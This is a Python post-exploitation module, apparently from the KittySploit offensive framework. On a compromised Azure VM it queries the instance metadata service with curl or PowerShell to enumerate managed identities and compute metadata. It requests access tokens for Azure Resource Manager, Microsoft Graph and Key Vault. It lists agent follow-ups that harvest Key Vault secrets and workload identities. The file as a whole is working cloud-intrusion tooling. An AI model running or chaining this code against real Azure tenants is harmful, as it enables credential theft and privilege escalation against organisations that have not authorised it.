#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""Map Azure managed identity exposure from guest IMDS and session metadata."""

from __future__ import annotations

import json
from typing import Any, Dict, List

from kittysploit import OptBool, OptString, Post, SessionType, print_error, print_info, print_status, print_success, print_table, print_warning
from lib.post.azure import AzurePostMixin


class Module(Post, AzurePostMixin):
    __info__ = {
        "name": "Azure Managed Identity Surface",
        "description": (
            "Summarize system-assigned and user-assigned managed identities via IMDS, "
            "list reachable OAuth2 token audiences, and correlate VM/subscription session metadata."
        ),
        "author": "KittySploit Team",
        "session_type": SessionType.AZURE_RUN_COMMAND,
        "tags": ["azure", "managed-identity", "imds", "gather", "cloud"],
        "agent": {
            "risk": "active",
            "approval_required": True,
            "produces": ["cloud_identity", "risk_signals"],
            "chain": {
                "suggested_followups": [
                    "post/azure/gather/managed_identity_token",
                    "post/azure/gather/role_assignments",
                    "post/azure/gather/key_vault_secrets",
                    "post/azure/analyze/rbac_privesc_paths",
                    "post/kubernetes/gather/workload_identity_harvest",
                ],
            },
        },
    }

    probe_graph = OptBool(True, "Request Microsoft Graph token via IMDS when available", False)
    probe_keyvault = OptBool(True, "Probe Key Vault resource audience via IMDS", False)
    export_json = OptString("", "Optional JSON export", False)

    def _imds_json(self, path: str) -> Dict[str, Any]:
        os_type = self._azure_os_type()
        if os_type == "windows":
            ps = (
                "$r = Invoke-RestMethod -Headers @{Metadata='true'} -Uri "
                f"'http://169.254.169.254{path}' -UseBasicParsing; "
                "$r | ConvertTo-Json -Compress -Depth 6"
            )
            raw = (self.cmd_execute(ps) or "").strip()
        else:
            cmd = f"curl -s -H Metadata:true 'http://169.254.169.254{path}'"
            raw = (self.cmd_execute(cmd) or "").strip()
        if not raw:
            return {"ok": False, "error": "empty"}
        try:
            return {"ok": True, "data": json.loads(raw)}
        except json.JSONDecodeError:
            return {"ok": True, "raw": raw[:2000]}

    def _token_probe(self, resource: str) -> Dict[str, Any]:
        return self._azure_imds_token_from_vm(resource)

    def run(self):
        try:
            self._azure_require_sdk()
        except Exception as exc:
            print_error(str(exc))
            return self.module_result(success=False, error=str(exc))

        sess = self._azure_session_data()
        print_info("=" * 80)
        print_status("Azure managed identity surface")
        print_info(f"  subscription: {self._azure_subscription_id() or 'unknown'}")
        print_info(f"  resource_group: {self._azure_resource_group() or 'unknown'}")
        print_info(f"  vm: {self._azure_vm_name() or 'unknown'}")

        identity_info = self._imds_json("/metadata/identity/info?api-version=2018-02-01")
        instance = self._imds_json("/metadata/instance?api-version=2021-12-13")

        identities: List[Dict[str, Any]] = []
        data = identity_info.get("data") if isinstance(identity_info.get("data"), dict) else {}
        for key, val in (data or {}).items():
            if isinstance(val, dict):
                identities.append({"name": key, **val})

        compute = {}
        if isinstance(instance.get("data"), dict):
            compute = instance["data"].get("compute") or {}

        rows = []
        for ident in identities:
            rows.append(
                (
                    ident.get("name", ""),
                    ident.get("clientId", ""),
                    ident.get("tenantId", ""),
                    ident.get("principalId", ""),
                )
            )
        if rows:
            print_table(["Identity", "Client ID", "Tenant", "Principal ID"], rows)
        else:
            print_warning("No user-assigned identity entries from IMDS /metadata/identity/info")

        if compute:
            print_status("Compute metadata (identity hints)")
            for key in ("name", "vmId", "location", "resourceGroupName", "subscriptionId"):
                if compute.get(key):
                    print_info(f"  {key}: {compute.get(key)}")

        tokens: Dict[str, Any] = {}
        arm = self._token_probe("https://management.azure.com/")
        tokens["management"] = {k: v for k, v in arm.items() if k != "access_token"}
        print_info(f"  ARM token: {'ok' if arm.get('ok') else arm.get('error', 'failed')}")

        if self.probe_graph:
            graph = self._token_probe("https://graph.microsoft.com/")
            tokens["graph"] = {k: v for k, v in graph.items() if k != "access_token"}
            print_info(f"  Graph token: {'ok' if graph.get('ok') else graph.get('error', 'failed')}")

        if self.probe_keyvault:
            vault = self._token_probe("https://vault.azure.net/")
            tokens["keyvault"] = {k: v for k, v in vault.items() if k != "access_token"}
            print_info(f"  Key Vault token: {'ok' if vault.get('ok') else vault.get('error', 'failed')}")

        payload = {
            "session": sess,
            "identities": identities,
            "compute": compute,
            "token_probes": tokens,
        }

        if self.export_json:
            path = str(self.export_json).lstrip("/")
            if self.write_out_dir(path, json.dumps(payload, indent=2), quiet=True):
                print_success(f"Exported to {self.output_dir_path(path)}")

        return self.module_result(success=True, data=payload)